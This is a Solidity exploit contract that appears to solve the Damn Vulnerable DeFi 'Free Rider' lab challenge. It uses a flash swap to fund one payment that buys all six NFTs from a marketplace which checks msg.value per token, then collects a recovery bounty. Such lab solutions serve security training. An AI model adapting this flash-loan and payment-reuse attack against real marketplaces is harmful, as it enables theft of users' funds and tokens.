// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IERC20 {
    function transfer(address to, uint256 amount) external returns (bool);
    function deposit() external payable;
    function withdraw(uint256 amount) external;
}

interface IPair {
    function swap(
        uint256 amount0Out,
        uint256 amount1Out,
        address to,
        bytes calldata data
    ) external;
}

interface IMarketplace {
    function token() external view returns (address);
    function offers(uint256 tokenId) external view returns (uint256);
    function buyMany(uint256[] calldata tokenIds) external payable;
}

interface INFT {
    function safeTransferFrom(address from, address to, uint256 tokenId, bytes calldata data) external;
}

/// Damn Vulnerable DeFi — Free Rider. The marketplace checks the payment
/// once per token against the whole transaction value, so one price buys
/// all six tokens. The pair funds that price for the length of the trade.
contract FreeRiderExploit {
    address private weth;
    address private marketplace;
    address private recovery;
    uint256 private borrowed;

    function attack(
        address pair,
        address weth_,
        address marketplace_,
        address recovery_,
        uint256 amount0Out,
        uint256 amount1Out
    ) external {
        weth = weth_;
        marketplace = marketplace_;
        recovery = recovery_;
        borrowed = amount0Out + amount1Out;
        IPair(pair).swap(amount0Out, amount1Out, address(this), hex"01");
    }

    function uniswapV2Call(address, uint256 amount0, uint256 amount1, bytes calldata) external {
        uint256 amount = amount0 + amount1;

        // Unwrap, buy every token for one price, hand them to the recovery
        // manager, and take its bounty.
        IERC20(weth).withdraw(amount);
        uint256[] memory ids = new uint256[](6);
        for (uint256 i = 0; i < 6; ++i) {
            ids[i] = i;
        }
        IMarketplace(marketplace).buyMany{value: amount}(ids);
        address nft = IMarketplace(marketplace).token();
        for (uint256 i = 0; i < 6; ++i) {
            INFT(nft).safeTransferFrom(address(this), recovery, i, abi.encode(address(this)));
        }

        // Repay the pair with a fee, and send whatever is left to the caller.
        uint256 owed = amount * 1000 / 997 + 1;
        IERC20(weth).deposit{value: owed}();
        IERC20(weth).transfer(msg.sender, owed);
        payable(tx.origin).transfer(address(this).balance);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }

    receive() external payable {}
}
